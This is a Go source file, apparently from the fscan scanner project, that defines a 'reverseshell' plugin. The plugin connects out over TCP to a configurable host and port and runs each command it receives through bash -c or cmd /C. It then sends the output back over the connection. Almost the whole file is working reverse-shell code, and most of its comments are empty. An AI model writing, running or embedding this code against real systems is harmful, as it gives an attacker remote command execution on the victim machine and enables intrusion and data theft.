//go:build (plugin_reverseshell || !plugin_selective) && !no_local

package local

import (
	"bufio"
	"context"
	"fmt"
	"io"
	"net"
	"os"
	"os/exec"
	"runtime"
	"strconv"
	"strings"

	"github.com/shadow1ng/fscan/common"
	"github.com/shadow1ng/fscan/common/i18n"
	"github.com/shadow1ng/fscan/plugins"
)

// ReverseShellPlugin Shell
//
// -
// - Shell
// -
type ReverseShellPlugin struct {
	plugins.BasePlugin
}

// NewReverseShellPlugin Shell
func NewReverseShellPlugin() *ReverseShellPlugin {
	return &ReverseShellPlugin{
		BasePlugin: plugins.NewBasePlugin("reverseshell"),
	}
}

// GetName Plugin

// Scan Shell -
func (p *ReverseShellPlugin) Scan(ctx context.Context, info *common.HostInfo, config *common.Config, state *common.State) *plugins.Result {
	var output strings.Builder

	// config
	target := config.LocalExploit.ReverseShellTarget
	if target == "" {
		target = "127.0.0.1:4444"
	}

	//
	host, portStr, err := net.SplitHostPort(target)
	if err != nil {
		host = target
		portStr = "4444"
	}

	port, err := strconv.Atoi(portStr)
	if err != nil {
		port = 4444
	}

	output.WriteString("=== GoShell ===\n")
	output.WriteString(fmt.Sprintf(": %s\n", target))
	output.WriteString(fmt.Sprintf(": %s\n\n", runtime.GOOS))

	// Shell
	err = p.startNativeReverseShell(ctx, host, port, state)
	if err != nil {
		output.WriteString(fmt.Sprintf("Shell: %v\n", err))
		return &plugins.Result{
			Success: false,
			Output:  output.String(),
			Error:   err,
		}
	}

	output.WriteString("✓ Shell\n")
	common.LogSuccess(i18n.Tr("reverseshell_complete", target))

	return &plugins.Result{
		Success: true,
		Type:    plugins.ResultTypeService,
		Output:  output.String(),
		Error:   nil,
	}
}

// startNativeReverseShell GoShell
func (p *ReverseShellPlugin) startNativeReverseShell(ctx context.Context, host string, port int, state *common.State) error {
	//
	conn, err := net.Dial("tcp", net.JoinHostPort(host, strconv.Itoa(port)))
	if err != nil {
		return fmt.Errorf(": %w", err)
	}
	defer func() { _ = conn.Close() }()

	common.LogSuccess(i18n.Tr("reverseshell_connected", host, port))

	// Shell
	state.SetReverseShellActive(true)
	defer func() {
		state.SetReverseShellActive(false)
	}()

	//
	welcomeMsg := fmt.Sprintf("Go Native Reverse Shell - %s/%s\n", runtime.GOOS, runtime.GOARCH)
	_, _ = conn.Write([]byte(welcomeMsg))
	_, _ = conn.Write([]byte("Type 'exit' to quit\n"))

	//
	reader := bufio.NewReader(conn)

	for {
		//
		select {
		case <-ctx.Done():
			_, _ = conn.Write([]byte("Shell session terminated by context\n"))
			return ctx.Err()
		default:
		}

		//
		prompt := fmt.Sprintf("%s> ", getCurrentDir())
		_, _ = conn.Write([]byte(prompt))

		//
		cmdLine, err := reader.ReadString('\n')
		if err != nil {
			if err == io.EOF {
				return nil
			}
			return fmt.Errorf(": %w", err)
		}

		//
		cmdLine = strings.TrimSpace(cmdLine)
		if cmdLine == "" {
			continue
		}

		//
		if cmdLine == "exit" {
			_, _ = conn.Write([]byte("Goodbye!\n"))
			return nil
		}

		//
		result := p.executeCommand(cmdLine)

		//
		_, _ = conn.Write([]byte(result + "\n"))
	}
}

// executeCommand
func (p *ReverseShellPlugin) executeCommand(cmdLine string) string {
	var cmd *exec.Cmd

	//
	switch runtime.GOOS {
	case "windows":
		cmd = exec.Command("cmd", "/C", cmdLine)
	case "linux", "darwin":
		cmd = exec.Command("bash", "-c", cmdLine)
	default:
		return fmt.Sprintf(": %s", runtime.GOOS)
	}

	//
	output, err := cmd.CombinedOutput()
	if err != nil {
		return fmt.Sprintf(": %v\n%s", err, string(output))
	}

	return string(output)
}

// getCurrentDir
func getCurrentDir() string {
	dir, err := os.Getwd()
	if err != nil {
		return "unknown"
	}
	return dir
}

func init() {
	RegisterLocalPlugin("reverseshell", func() Plugin {
		return NewReverseShellPlugin()
	})
}
